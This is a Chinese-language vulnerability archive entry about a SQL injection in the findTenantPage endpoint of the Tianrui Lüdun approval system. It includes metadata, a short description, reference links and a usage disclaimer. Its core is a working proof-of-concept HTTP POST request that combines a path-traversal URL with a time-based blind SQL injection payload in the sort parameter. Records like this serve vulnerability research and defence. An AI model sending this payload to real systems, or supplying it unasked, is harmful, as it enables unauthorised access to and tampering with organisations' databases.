---
title: 天锐绿盾审批系统findTenantPage存在SQL注入漏洞
cve: ''
severity: 中危
type: SQL注入
vendor: 天锐绿盾
product: 天锐绿盾审批系统
published: '2025-08-12'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9900.html
biupoc_url: https://poc.biu.life/ti/Bq5OTbtLIXOPQiBmpsq1VUvJ0HwNc_KTubXU8yBv8x9dCSqUMy82SIgELGfrXIiuHuZl0lcgamSzfym3XJTM1jdiIxjAPtik2NEGIJw6JHTb-90RNtA
references:
- https://mrxn.net/jswz/trwfe-findTenantPage-sqli.html
- https://www.gm7.org/archives/48561
- https://www.ddpoc.com/DVB-2025-9900.html
- https://www.this-is-y.top/2025/09/02/%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%BE%E5%AE%A1%E6%89%B9%E7%B3%BB%E7%BB%9F/
- https://avd.aliyun.com/detail?id=AVD-2025-11311
- https://cn-sec.com/archives/5043905.html
- https://zone.ci/e/tags/?tagname=%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%BE%E5%AE%A1%E6%89%B9%E7%B3%BB%E7%BB%9F
---

# 天锐绿盾审批系统findTenantPage存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Bq5OTbtLIXOPQiBmpsq1VUvJ0HwNc_KTubXU8yBv8x9dCSqUMy82SIgELGfrXIiuHuZl0lcgamSzfym3XJTM1jdiIxjAPtik2NEGIJw6JHTb-90RNtA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：SQL注入
- **影响产品**：天锐绿盾审批系统
- **收录日期**：2025-08-12
- **PoC 状态**：Public

## 描述

天锐绿盾审批系统findTenantPage存在SQL注入漏洞。该漏洞允许攻击者通过构造恶意的SQL查询参数，直接操控数据库查询语句，从而获取未授权的数据、修改数据库内容或执行其他恶意操作。这种安全隐患可能导致敏感信息泄露和系统安全性下降。为防止SQL注入攻击，建议对输入数据进行严格的验证和参数化查询，以确保数据库操作的安全性。

## PoC

```http
POST /trwfe/service/../invoker/findTenantPage.do HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

sort=(SELECT+2005+FROM+(SELECT(SLEEP(3)))IEWh)
```

独立文件：[`pocs/2025/2025_天锐绿盾审批系统findtenantpage存在sql注入漏洞.http`](../../pocs/2025/2025_天锐绿盾审批系统findtenantpage存在sql注入漏洞.http)


## 参考链接

- https://mrxn.net/jswz/trwfe-findTenantPage-sqli.html
- https://www.gm7.org/archives/48561
- https://www.ddpoc.com/DVB-2025-9900.html
- https://www.this-is-y.top/2025/09/02/%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%BE%E5%AE%A1%E6%89%B9%E7%B3%BB%E7%BB%9F/
- https://avd.aliyun.com/detail?id=AVD-2025-11311
- https://cn-sec.com/archives/5043905.html
- https://zone.ci/e/tags/?tagname=%E5%A4%A9%E9%94%90%E7%BB%BF%E7%9B%BE%E5%AE%A1%E6%89%B9%E7%B3%BB%E7%BB%9F
